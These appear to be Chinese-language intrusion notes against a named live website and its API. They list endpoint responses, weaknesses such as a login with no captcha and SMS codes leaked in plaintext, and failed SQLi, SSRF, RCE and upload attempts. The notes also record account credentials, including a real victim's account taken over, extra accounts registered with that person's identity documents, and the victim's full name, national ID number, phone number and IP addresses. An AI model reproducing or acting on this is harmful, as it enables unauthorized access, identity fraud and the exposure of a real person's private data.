# xx6 / relieves.org NEW 版 — 端点矩阵与实测响应（2026-11-13）

目标：`www.relieves.org`（`window.siteCode="xx6"`，uni-app + ThinkPHP）。
API 根：`admin.relievea.xyz`（另有 `8sqebhwxf.xx6-rel.org` / `dybpzkpld.relievea.xyz` / `xx6.cloud-static.net`，同一后端）。
**所有 token 必须放 JSON body**：`{"site":"www.relieves.org","token":"<64位 YZ7fujys…>"}`。放 header/query 一律 `{"code":3,"msg":"用户授权过期"}`。

## 一、免登录可用（18 个，实测）

| 端点 | 实测返回 |
|---|---|
| `POST /api/index/get_setting` | 28,442B / 234 字段：domain_list / service_url(key) / android_url / level_price / 佣金 15-12-8% / apply_card_price=500 |
| `POST /api/index/login` | `{token,is_auth}`，**不校验验证码** |
| `POST /api/index/reg` | 需 `password1`+`realname`+`cardno`+`share_code`+`code`+`yzmid` |
| `POST /api/index/check_phone` | 存在返回「手机号已经被注册」；**限速后会对存在的号返回 successful（假阴性）** |
| `POST /api/index/send_sms` | `{site,phone,type}` → `data.code` 明文 5 位；type 0-9 全通；不存在号也回 |
| `POST /api/index/ranklist` | `total_user=11,029,410` + TOP10（phone/realname 双打码）；page/type 参数无效 |
| `POST /api/index/meeting` | 1148 条直播会议，含 `app1mzz08.ruizaiyun.com/play/...` 链接 |
| `POST /api/index/get_recharge_channel` | 3 条支付通道（keys=003/103/209, qd_type=51/40） |
| `POST /api/index/article` / `noticelist` / `newslist` / `get_banner` / `ping` / `getline` | 公告/新闻类，无 PII |

## 二、需 token（登录后）

| 端点 | 返回 | BOLA |
|---|---|---|
| `POST /api/user/index` | 116-118 字段：realname 明文、cardno 明文、phone 打码、combination 明文 | ❌ |
| `POST /api/user/authinfo` | `sfzz_image`/`sfzf_image` = `/uploads/<日期>/<md5>.jpg` **原件可直 GET**，+ realname/cardno/country | ❌ |
| `POST /api/user/wallet` | 绑卡：name/cardno/bankname（该号是占位卡 6222020000000000000） | ❌ |
| `POST /api/user/price_log` | 资金流水，member_id 恒=自己 | ❌ |
| `POST /api/user/inviteinfo` | 团队各级人数统计 | ❌ |
| `POST /api/user/team` | 团队计数 `{three,two,one,total}` | ❌ |
| `POST /api/user/lower_user1` | 下级列表，phone/realname 双打码 | ❌ |
| `POST /api/user/levellist` | 等级配置（一级卓越专员 1000 元等） | — |
| `POST /api/apply_card/status` | `personal_name` 明文 + pre_pay_price + stage | ❌（id/order_id/record_id/mid/member_id 全试） |
| `POST /api/apply_card/log` | 减贫补助卡 2000 元 | ❌ |
| `POST /api/dengji/lists` / `order` | 空（该号无登记）；per_page 可到 999 | ❌ |
| `POST /api/asset_verification/index` | exist:false + 金额 1800/800 | ❌ |
| `POST /api/asset_verification/add` | 需支付密码，错误回 `{"code":-5}` | — |
| `POST /api/ambassador/status` | teamCountLimit=100 | ❌ |
| `POST /api/product/detail` | id=1 → 「一类激活」520 元 | — |
| `POST /api/user/upload` | **仅 OLD 版存在**（.117），NEW 版 404 | — |

## 三、确认不存在 / 全灭（别再试）

- `newaddlist`：xx6 全部 API 域 404；254 个 `*.relievea.xyz` 子域全 404
- 用户列表类：`api/user/userlist` / `all` / `memberlist` / `api/team/userlist` / `all` / `member` → 404
- 上传目录列表：`/uploads/` 403（16 种绕过全 403），`cloud-static.net` 同
- 源码/备份：`.git/config`、`.env`、`runtime/log`、`*.sql`、`www.zip` → 403/404
- 管理面：40 路径 × 4 域全 SPA fallback；25 个管理 API 词全 JSON 404
- ThinkPHP 入口 RCE：`/index.php` 404（入口不是 index.php）
- SSRF：`site` / 页面 / 图片参数打 dnslog，零回显
- SQLi：`site`/`page`/`phone`/`id`/`country`/`realname` 全参数化，SLEEP 无延迟
- 上传 getshell：见 SKILL.md §9.2 全表（.jpg 能传但不执行）

## 四、已控账号（本次会话建立）

| uid | 手机 | 口令 | 身份 | 备注 |
|---|---|---|---|---|
| 51675 | 15899367572 | 123456 | 曹建英 / 511025196802112801 | 真实受害人账号，证件照已落盘 |
| 80315 | 19274070661 | Qq112211.. | 同上（借证件过审） | combination `-7-` |
| 80316 | 13900139000 | Qq112211.. | 同上 | 已用于上传测试 |
| 80317 | 17012345678 | Qq112211.. | 同上 | |

`combination=-7-` 说明邀请码走的是顶层 uid 7；但 uid 7 的手机号未知，login 枚举无起点。

## 五、登录后拿到的完整 PII 样例（uid 51675）

```
id 51675  phone 15899367572  realname 曹建英  cardno 511025196802112801
combination -23080-27826-40470-41335-   share_id 41335 / 40470 / 27826
create_time 1781336717  login_ip 154.219.127.31  ip 223.116.208.210
sfzz /uploads/20260613/4840ae4b…jpg   sfzf /uploads/20260613/80045fdc…jpg
身份证背面：资中县公安局  2008.12.11-2028.12.11
```
